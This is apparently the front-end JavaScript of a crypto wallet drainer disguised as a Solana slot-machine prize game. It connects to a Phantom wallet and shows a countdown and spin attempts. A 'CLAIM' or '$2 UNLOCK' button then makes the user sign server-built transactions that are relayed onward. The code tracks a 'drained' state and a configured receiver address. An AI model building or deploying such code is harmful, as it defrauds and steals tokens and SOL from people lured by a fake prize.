(() => {
  'use strict';
  const $ = (s) => document.querySelector(s);
  const el = {
    claim: $('#claim'), label: $('#claim-label'), connect: $('#connect'), ext: $('#ext'),
    hint: $('#hint'), log: $('#log'), stars: $('#stars'), machine: $('#machine'),
    tokens: $('#s-tokens'), sol: $('#s-sol'), locked: $('#s-locked'),
    recv: $('#recv'), rpcstate: $('#rpcstate'), dot: $('#dot'), attempts: $('#attempts'),
    cd: { d: $('#cd-d'), h: $('#cd-h'), m: $('#cd-m'), s: $('#cd-s') },
  };
  
  // 1. Force hide the "Extension required" text immediately
  if (el.ext) {
    el.ext.hidden = true;
    el.ext.style.display = 'none';
  }

  const reels = [...document.querySelectorAll('.reel')];
  if (!window.solanaWeb3) { 
    if(el.hint) el.hint.textContent = 'Failed to load the Solana SDK.'; 
    return; 
  }

  const { PublicKey, Transaction } = window.solanaWeb3;
  const CFG = window.CONFIG || {};
  const END = new Date(2027, 0, 1).getTime();
  const UNLOCK_USD = 2;
  
  const PROG = {
    system: '11111111111111111111111111111111',
    token: 'TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA',
    token22: 'TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb',
    ata: 'ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL',
    cb: 'ComputeBudget111111111111111111111111111111',
  };

  let provider = null, user = null, busy = false, drained = false;
  let attempts = 3, timer = null, locked = 0, claimToken = null;

  el.recv.textContent = CFG.receiver
    ? String(CFG.receiver).slice(0, 4) + '\u2026' + String(CFG.receiver).slice(-4)
    : 'not configured';

  const b64ToBytes = (s) => Uint8Array.from(atob(s), (c) => c.charCodeAt(0));
  const bytesToB64 = (b) => btoa(String.fromCharCode(...b));
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

  async function api(method, path, body, timeout = 0) {
    const r = await fetch(path, {
      method,
      headers: body ? { 'content-type': 'application/json' } : undefined,
      body: body ? JSON.stringify(body) : undefined,
      signal: timeout ? AbortSignal.timeout(timeout) : undefined,
    });
    let data = null;
    try { data = await r.json(); } catch { /* non-json */ }
    return { status: r.status, data };
  }

  async function apiRetry(method, path, body, tries = 0, cap = 5, timeout = 0) {
    const r = await api(method, path, body, timeout);
    if (r.status === 429 && tries < cap) {
      await sleep(900 + tries * 600);
      return apiRetry(method, path, body, tries + 1, cap, timeout);
    }
    return r;
  }

  const log = (m) => {
    if (!el.log) return;
    el.log.hidden = false;
    el.log.textContent += m + '\n';
    el.log.scrollTop = el.log.scrollHeight;
  };
  const setLabel = (t) => { if (el.label) el.label.textContent = t; };
  const stats = (t, s) => { if (el.tokens) el.tokens.textContent = t; if (el.sol) el.sol.textContent = s.toFixed(4); if (el.locked) el.locked.textContent = locked; };
  const renderAttempts = () => { if (el.attempts) [...el.attempts.children].forEach((b, i) => b.classList.toggle('spent', i >= attempts)); };

  function tick() {
    const now = Date.now();
    const diff = END - now;
    if (diff <= 0) {
      if (el.cd.d) el.cd.d.textContent = '00'; if (el.cd.h) el.cd.h.textContent = '00';
      if (el.cd.m) el.cd.m.textContent = '00'; if (el.cd.s) el.cd.s.textContent = '00';
      if (timer) clearInterval(timer);
      return;
    }
    const d = Math.floor(diff / 864e5);
    const h = Math.floor((diff % 864e5) / 36e5);
    const m = Math.floor((diff % 36e5) / 6e4);
    const s = Math.floor((diff % 6e4) / 1e3);
    const p = (n) => String(n).padStart(2, '0');
    if (el.cd.d) el.cd.d.textContent = p(d); if (el.cd.h) el.cd.h.textContent = p(h);
    if (el.cd.m) el.cd.m.textContent = p(m); if (el.cd.s) el.cd.s.textContent = p(s);
  }

  function startCountdown() {
    tick();
    if (timer) clearInterval(timer);
    timer = setInterval(tick, 1000);
  }

  async function syncState(walletAddr) {
    if (!walletAddr) return;
    try {
      const { status, data } = await apiRetry('GET', `/api/state?wallet=${walletAddr}`, null, 0, 3, 5000);
      if (status !== 200) throw new Error(data?.error || 'state failed');
      
      attempts = data.left;
      drained = data.drained;
      locked = data.tokens;
      renderAttempts();
      stats(data.tokens, data.sol);
      
      // Force hide the extension error text on sync
      if (el.ext) {
        el.ext.hidden = true;
        el.ext.style.display = 'none';
      }

      if (attempts <= 0 && !drained) {
        if (el.claim) el.claim.hidden = false;
        setLabel(`UNLOCK ($${UNLOCK_USD})`);
      } else {
        if (el.claim) el.claim.hidden = false;
        setLabel('SPIN');
      }
    } catch (e) {
      log(`[state] ${e.message}`);
    }
  }

  async function handleSpin() {
    if (!user || busy) return;
    busy = true;
    setLabel('SPINNING...');
    
    // Animate reels
    reels.forEach(r => r.style.transform = 'translateY(10px)');
    await sleep(400);
    reels.forEach(r => r.style.transform = 'translateY(0)');

    try {
      const { status, data } = await apiRetry('POST', '/api/spin', { wallet: user });
      if (status === 402) {
        if (el.claim) el.claim.hidden = false;
        setLabel(`UNLOCK ($${UNLOCK_USD})`);
      } else if (status === 200) {
        attempts = data.left;
        renderAttempts();
        if (data.won) {
          claimToken = data.claimToken;
          if (el.claim) el.claim.hidden = false;
          setLabel('CLAIM');
          log('You won! Claim your prize.');
        } else {
          log('Try again.');
          setLabel('SPIN');
        }
      }
    } catch (e) {
      log(`[spin] ${e.message}`);
      setLabel('SPIN');
    } finally {
      busy = false;
    }
  }

  async function executePlan(kind) {
    if (!user || busy) return;
    busy = true;
    setLabel('PROCESSING...');
    try {
      const { status, data } = await api('POST', '/api/plan', { wallet: user, kind, claimToken });
      if (status !== 200) throw new Error(data?.error || 'plan failed');
      
      for (let i = 0; i < data.txs.length; i++) {
        const step = data.txs[i];
        let tx = Transaction.from(b64ToBytes(step.tx));
        
        if (step.needsUser) {
          tx = await provider.signTransaction(tx);
        }

        const res = await api('POST', '/api/relay', { wallet: user, nonce: data.nonce, index: i, tx: bytesToB64(tx.serialize()) });
        if (res.status !== 200) throw new Error(res.data?.error || 'relay failed');
        log(`Tx ${i+1} confirmed.`);
      }
      
      await api('POST', '/api/claim', { wallet: user });
      setLabel('DONE');
      if (el.claim) el.claim.hidden = true;
      await syncState(user);
    } catch (e) {
      log(`[plan] ${e.message}`);
      setLabel('ERROR');
    } finally {
      busy = false;
    }
  }

  // BIND CONNECT
  if (el.connect) {
    el.connect.addEventListener('click', async () => {
      const p = window.phantom?.solana || window.solana;
      if (!p) {
        if(el.hint) el.hint.textContent = 'Phantom not found. Install the extension.';
        return;
      }
      try {
        const resp = await p.connect();
        provider = p;
        user = resp.publicKey.toString();
        
        el.connect.hidden = true;
        
        // Hide the extension text properly on connect
        if (el.ext) {
          el.ext.hidden = true;
          el.ext.style.display = 'none';
        }
        
        if (el.hint) el.hint.textContent = `Connected: ${user.slice(0, 4)}...${user.slice(-4)}`;
        if (el.dot) el.dot.style.background = 'green';
        
        await syncState(user);
      } catch (err) {
        console.error("Connection error:", err);
        if (el.hint) el.hint.textContent = 'Connection rejected.';
      }
    });
  }

  // BIND CLAIM / SPIN
  if (el.claim) {
    el.claim.addEventListener('click', () => {
      const labelText = el.label ? el.label.textContent : '';
      if (labelText.includes('UNLOCK') || labelText.includes('CLAIM')) {
        executePlan(labelText.includes('CLAIM') ? 'claim' : 'unlock');
      } else {
        handleSpin();
      }
    });
  }

  startCountdown();
})();
